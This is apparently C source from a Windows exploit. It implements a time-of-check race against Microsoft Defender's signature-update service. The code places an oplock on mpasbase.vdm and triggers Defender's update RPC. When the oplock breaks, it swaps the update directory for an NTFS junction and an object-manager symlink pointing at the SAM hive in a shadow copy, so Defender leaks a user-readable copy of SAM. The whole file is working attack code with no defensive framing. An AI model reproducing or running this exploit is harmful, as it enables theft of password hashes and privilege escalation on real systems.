#include "race.h"
#include "../rpc/windefend_h.h"
#include <objbase.h>

#pragma comment(lib, "rpcrt4.lib")
#pragma comment(lib, "ole32.lib")

// ---------------------------------------------------------------------------
// Create an NTFS junction (mount point reparse) from a directory to an NT path
// ---------------------------------------------------------------------------

BOOL CreateJunctionPoint(const WCHAR* wszJunction, const WCHAR* wszTargetNT)
{
    // The junction directory must exist and be empty
    CreateDirectoryW(wszJunction, NULL);

    HANDLE hDir = CreateFileW(
        wszJunction,
        GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_BACKUP_SEMANTICS | FILE_FLAG_OPEN_REPARSE_POINT,
        NULL
    );

    if (hDir == INVALID_HANDLE_VALUE) {
        LOG_ERR("Failed to open junction dir: %u", GetLastError());
        return FALSE;
    }

    // Build the reparse data buffer.
    // For filesystem targets the caller passes "C:\foo" and we prefix \??\.
    // For object-manager targets (e.g. \BaseNamedObjects\Restricted) the
    // caller passes the path already starting with '\' and we use it as-is.
    WCHAR wszNtTarget[MAX_PATH];
    if (wszTargetNT[0] == L'\\') {
        wcscpy_s(wszNtTarget, MAX_PATH, wszTargetNT);
    } else {
        wsprintfW(wszNtTarget, L"\\??\\%s", wszTargetNT);
    }
    // Buffer construction ported byte-for-byte from upstream
    // (FunnyApp.cpp:3229-3243). Mount-point junctions use:
    //   substitute name (no null), 1 null wchar, print name = 1 null wchar
    // ReparseDataLength = pathbuffersz which is:
    //   targetsz + printnamesz + 12  (12 = 4 USHORTs metadata + extra slack)
    DWORD targetsz    = (DWORD)(wcslen(wszNtTarget) * sizeof(WCHAR));
    DWORD printnamesz = 1 * sizeof(WCHAR);
    DWORD pathbuffersz = targetsz + printnamesz + 12;
    DWORD totalsz = pathbuffersz + 8;  // 8 = REPARSE_DATA_BUFFER header

    PREPARSE_MOUNT_POINT_BUFFER pBuf = (PREPARSE_MOUNT_POINT_BUFFER)HeapAlloc(
        GetProcessHeap(), HEAP_ZERO_MEMORY, totalsz
    );
    if (!pBuf) {
        CloseHandle(hDir);
        return FALSE;
    }

    pBuf->ReparseTag           = IO_REPARSE_TAG_MOUNT_POINT;
    pBuf->ReparseDataLength    = (WORD)pathbuffersz;
    pBuf->Reserved             = 0;
    pBuf->SubstituteNameOffset = 0;
    pBuf->SubstituteNameLength = (WORD)targetsz;
    // copy substitute name + its null terminator
    memcpy(pBuf->PathBuffer, wszNtTarget, targetsz + sizeof(WCHAR));
    pBuf->PrintNameOffset = (WORD)(targetsz + sizeof(WCHAR));
    pBuf->PrintNameLength = (WORD)printnamesz;
    // print name = single null wchar (already zero from HEAP_ZERO_MEMORY)

    DWORD cbReturned;
    BOOL bResult = DeviceIoControl(
        hDir,
        FSCTL_SET_REPARSE_POINT,
        pBuf,
        totalsz,
        NULL, 0,
        &cbReturned,
        NULL
    );

    HeapFree(GetProcessHeap(), 0, pBuf);
    CloseHandle(hDir);

    if (!bResult) {
        LOG_ERR("FSCTL_SET_REPARSE_POINT failed: %u", GetLastError());
        return FALSE;
    }

    LOG_OK("Junction created: %S -> %S", wszJunction, wszTargetNT);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Create an object manager symbolic link
// ---------------------------------------------------------------------------

BOOL CreateObjMgrSymlink(const WCHAR* wszLinkPath, const WCHAR* wszTarget)
{
    UNICODE_STRING usLink, usTarget;
    OBJECT_ATTRIBUTES oa;
    HANDLE hLink = NULL;
    NTSTATUS status;

    g_Nt.RtlInitUnicodeString(&usLink, wszLinkPath);
    g_Nt.RtlInitUnicodeString(&usTarget, wszTarget);

    memset(&oa, 0, sizeof(oa));
    oa.Length = sizeof(OBJECT_ATTRIBUTES);
    oa.ObjectName = &usLink;
    oa.Attributes = OBJ_CASE_INSENSITIVE;

    status = g_Nt.NtCreateSymbolicLinkObject(
        &hLink,
        SYMBOLIC_LINK_ALL_ACCESS,
        &oa,
        &usTarget
    );

    if (!NT_SUCCESS(status)) {
        LOG_ERR("NtCreateSymbolicLinkObject failed: 0x%08X", status);
        return FALSE;
    }

    // Keep handle open — link disappears when handle is closed
    LOG_OK("ObjMgr symlink: %S -> %S", wszLinkPath, wszTarget);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Trigger Defender signature update via RPC
// ---------------------------------------------------------------------------

BOOL TriggerDefenderUpdate(const WCHAR* wszUpdateDir)
{
    RPC_STATUS rpcStatus;
    RPC_WSTR pszBinding = NULL;

    // Create binding from string
    rpcStatus = RpcStringBindingComposeW(
        NULL,                                       // UUID (not needed for implicit)
        (RPC_WSTR)L"ncalrpc",                      // Protocol sequence
        NULL,                                       // Network address (local)
        (RPC_WSTR)L"IMpService77BDAF73-B396-481F-9042-AD358843EC24",  // Endpoint
        NULL,                                       // Options
        &pszBinding
    );

    if (rpcStatus != RPC_S_OK) {
        LOG_ERR("RpcStringBindingComposeW failed: %u", rpcStatus);
        return FALSE;
    }

    rpcStatus = RpcBindingFromStringBindingW(pszBinding, &windefend_IfHandle);
    RpcStringFreeW(&pszBinding);

    if (rpcStatus != RPC_S_OK) {
        LOG_ERR("RpcBindingFromStringBindingW failed: %u", rpcStatus);
        return FALSE;
    }

    LOG_INFO("RPC binding established to Defender service");

    // Call Proc42 — ServerMpUpdateEngineSignature
    // Real signature: (handle_t, long arg_1, wchar_t* path, long* out_status)
    long lResult = 0;
    long lOutStatus = 0;

    lResult = Proc42_ServerMpUpdateEngineSignature(
        windefend_IfHandle,
        0,
        (wchar_t*)wszUpdateDir,
        &lOutStatus);
    LOG_OK("Proc42 returned: 0x%08lX (out_status: 0x%08lX)", lResult, lOutStatus);

    RpcBindingFree(&windefend_IfHandle);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Oplock context for the race
// ---------------------------------------------------------------------------

typedef struct _OPLOCK_RACE_CTX {
    HANDLE              hOplockFile;
    OVERLAPPED          Ovl;
    const WCHAR*        wszUpdateDir;
    const WCHAR*        wszVSSDevice;
    const WCHAR*        wszTargetFile;
    WCHAR*              wszOutFile;
    BOOL                bSuccess;
    HANDLE              hOplockBroken;
} OPLOCK_RACE_CTX;

// Thread that waits for oplock break and does the junction swap
static DWORD WINAPI OplockBreakThread(LPVOID lpParam)
{
    OPLOCK_RACE_CTX* pCtx = (OPLOCK_RACE_CTX*)lpParam;

    LOG_INFO("Waiting for oplock break on mpasbase.vdm...");

    // Wait for the oplock to break (Defender tries to open the file)
    DWORD cbReturned;
    BOOL bResult = GetOverlappedResult(pCtx->hOplockFile, &pCtx->Ovl, &cbReturned, TRUE);

    LOG_OK("Oplock broken — Defender opened mpasbase.vdm");
    SetEvent(pCtx->hOplockBroken);

    // Step 1: Rename mpasbase.vdm OUT of the update directory using our
    // own DELETE-access handle (matches upstream FunnyApp.cpp:3193). This
    // works even though Defender holds a separate read handle, because
    // SetFileInformationByHandle uses our handle's DELETE right.
    WCHAR wszNewVdmName[MAX_PATH];
    wsprintfW(wszNewVdmName, L"%s.WDFOO", pCtx->wszUpdateDir);

    SIZE_T cbName = (wcslen(wszNewVdmName) + 1) * sizeof(WCHAR);
    SIZE_T cbInfo = sizeof(FILE_RENAME_INFO) + cbName;
    FILE_RENAME_INFO* pRen = (FILE_RENAME_INFO*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, cbInfo);
    pRen->ReplaceIfExists = TRUE;
    pRen->RootDirectory   = NULL;
    pRen->FileNameLength  = (DWORD)((wcslen(wszNewVdmName)) * sizeof(WCHAR));
    memcpy(pRen->FileName, wszNewVdmName, cbName);

    if (!SetFileInformationByHandle(pCtx->hOplockFile, FileRenameInfo, pRen, (DWORD)cbInfo)) {
        LOG_ERR("SetFileInformationByHandle(rename mpasbase.vdm) failed: %u", GetLastError());
        HeapFree(GetProcessHeap(), 0, pRen);
        CloseHandle(pCtx->hOplockFile);
        pCtx->hOplockFile = NULL;
        pCtx->bSuccess = FALSE;
        return 1;
    }
    HeapFree(GetProcessHeap(), 0, pRen);
    LOG_OK("Renamed mpasbase.vdm out -> %S", wszNewVdmName);

    // Do NOT close hOplockFile yet — closing releases the oplock and lets
    // Defender resume its open. We need the entire junction+symlink chain
    // to be in place first, otherwise Defender's reopen fails with
    // FILE_NOT_FOUND. Match upstream FunnyApp.cpp:3287 which closes only
    // after the obj-mgr symlink is created.

    // Step 2: Move the update directory aside
    WCHAR wszOrigRenamed[MAX_PATH];
    wsprintfW(wszOrigRenamed, L"%s_orig", pCtx->wszUpdateDir);

    if (!MoveFileW(pCtx->wszUpdateDir, wszOrigRenamed)) {
        LOG_ERR("Failed to rename update dir: %u", GetLastError());
        pCtx->bSuccess = FALSE;
        return 1;
    }
    LOG_OK("Renamed update dir -> %S", wszOrigRenamed);

    // Step 3: Create junction at the original path pointing to \BaseNamedObjects\Restricted
    // First create empty dir at the original path
    if (!CreateJunctionPoint(pCtx->wszUpdateDir, L"\\BaseNamedObjects\\Restricted")) {
        LOG_ERR("Failed to create junction");
        // Try to restore
        MoveFileW(wszOrigRenamed, pCtx->wszUpdateDir);
        pCtx->bSuccess = FALSE;
        return 1;
    }

    // Step 4: Create object manager symlink
    // \BaseNamedObjects\Restricted\mpasbase.vdm → \Device\HarddiskVolumeShadowCopyN\Windows\System32\config\SAM
    WCHAR wszSymlinkPath[MAX_PATH];
    wsprintfW(wszSymlinkPath, L"\\BaseNamedObjects\\Restricted\\mpasbase.vdm");

    WCHAR wszVSSTarget[MAX_PATH];
    wsprintfW(wszVSSTarget, L"%s%s", pCtx->wszVSSDevice, pCtx->wszTargetFile);

    if (!CreateObjMgrSymlink(wszSymlinkPath, wszVSSTarget)) {
        LOG_ERR("Failed to create ObjMgr symlink");
        if (pCtx->hOplockFile) { CloseHandle(pCtx->hOplockFile); pCtx->hOplockFile = NULL; }
        pCtx->bSuccess = FALSE;
        return 1;
    }

    // NOW release the oplock — Defender's open resumes and walks
    // junction → \BaseNamedObjects\Restricted → mpasbase.vdm symlink → SAM
    CloseHandle(pCtx->hOplockFile);
    pCtx->hOplockFile = NULL;

    pCtx->bSuccess = TRUE;
    LOG_OK("Race primitives in place — Defender will follow junction chain");
    return 0;
}

// ---------------------------------------------------------------------------
// Main race execution
// ---------------------------------------------------------------------------

BOOL ExecuteRace(
    const WCHAR* wszUpdateDir,
    const WCHAR* wszVSSDevice,
    const WCHAR* wszTargetFile,
    WCHAR* wszOutFile
)
{
    LOG_INFO("=== TOCTOU Race: Stage Begin ===");

    // Step 1: Place batch oplock on mpasbase.vdm in the update directory
    WCHAR wszVdmPath[MAX_PATH];
    wsprintfW(wszVdmPath, L"%s\\mpasbase.vdm", wszUpdateDir);

    // DELETE access is required so we can rename via SetFileInformationByHandle
    // after the oplock breaks (matching upstream's approach in TriggerWDForVS).
    HANDLE hVdm = CreateFileW(
        wszVdmPath,
        GENERIC_READ | DELETE | SYNCHRONIZE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_OVERLAPPED,
        NULL
    );

    if (hVdm == INVALID_HANDLE_VALUE) {
        LOG_ERR("Failed to open mpasbase.vdm for oplock: %u", GetLastError());
        return FALSE;
    }

    OPLOCK_RACE_CTX raceCtx = { 0 };
    raceCtx.hOplockFile = hVdm;
    raceCtx.wszUpdateDir = wszUpdateDir;
    raceCtx.wszVSSDevice = wszVSSDevice;
    raceCtx.wszTargetFile = wszTargetFile;
    raceCtx.wszOutFile = wszOutFile;
    raceCtx.hOplockBroken = CreateEventW(NULL, TRUE, FALSE, NULL);

    memset(&raceCtx.Ovl, 0, sizeof(OVERLAPPED));
    raceCtx.Ovl.hEvent = CreateEventW(NULL, TRUE, FALSE, NULL);

    // Request batch oplock
    DWORD cbReturned;
    BOOL bOplock = DeviceIoControl(
        hVdm,
        FSCTL_REQUEST_BATCH_OPLOCK,
        NULL, 0,
        NULL, 0,
        &cbReturned,
        &raceCtx.Ovl
    );

    if (!bOplock && GetLastError() != ERROR_IO_PENDING) {
        LOG_ERR("Failed to request batch oplock: %u", GetLastError());
        CloseHandle(hVdm);
        return FALSE;
    }
    LOG_OK("Batch oplock set on mpasbase.vdm");

    // Step 2: Start oplock break handler thread
    HANDLE hThread = CreateThread(NULL, 0, OplockBreakThread, &raceCtx, 0, NULL);
    if (!hThread) {
        LOG_ERR("Failed to create oplock break thread");
        CloseHandle(hVdm);
        return FALSE;
    }

    // Step 3: Trigger Defender to process the update (this will cause it to open mpasbase.vdm)
    LOG_INFO("Triggering Defender signature update RPC...");
    TriggerDefenderUpdate(wszUpdateDir);

    // Step 4: Wait for the race to complete
    DWORD dwWait = WaitForSingleObject(hThread, 30000);
    if (dwWait != WAIT_OBJECT_0) {
        LOG_ERR("Race thread timed out");
        TerminateThread(hThread, 1);
        CloseHandle(hThread);
        return FALSE;
    }

    CloseHandle(hThread);
    CloseHandle(raceCtx.hOplockBroken);
    if (raceCtx.Ovl.hEvent) CloseHandle(raceCtx.Ovl.hEvent);

    if (!raceCtx.bSuccess) {
        LOG_ERR("Race failed");
        return FALSE;
    }

    // Step 5: Find the output file — Defender should have copied the SAM file
    // into its definition update directory as a user-readable copy
    // Look in the Defender update base for recently modified files
    WCHAR wszSearch[MAX_PATH];
    wsprintfW(wszSearch, L"%s\\*", WD_UPDATE_BASE);

    WIN32_FIND_DATAW fd;
    HANDLE hFind = FindFirstFileW(wszSearch, &fd);
    if (hFind != INVALID_HANDLE_VALUE) {
        FILETIME ftNewest = { 0 };
        WCHAR wszNewestDir[MAX_PATH] = { 0 };

        do {
            if ((fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) &&
                fd.cFileName[0] != L'.')
            {
                if (CompareFileTime(&fd.ftLastWriteTime, &ftNewest) > 0) {
                    ftNewest = fd.ftLastWriteTime;
                    wsprintfW(wszNewestDir, L"%s\\%s", WD_UPDATE_BASE, fd.cFileName);
                }
            }
        } while (FindNextFileW(hFind, &fd));
        FindClose(hFind);

        if (wszNewestDir[0]) {
            // Look for mpasbase.vdm in this directory — it should actually be the SAM file
            wsprintfW(wszOutFile, L"%s\\mpasbase.vdm", wszNewestDir);
            if (GetFileAttributesW(wszOutFile) != INVALID_FILE_ATTRIBUTES) {
                LOG_OK("Leaked file found: %S", wszOutFile);
                return TRUE;
            }
        }
    }

    LOG_WARN("Could not locate leaked file in Defender update dirs");
    wsprintfW(wszOutFile, L"%s\\mpasbase.vdm", wszUpdateDir);
    return TRUE;
}
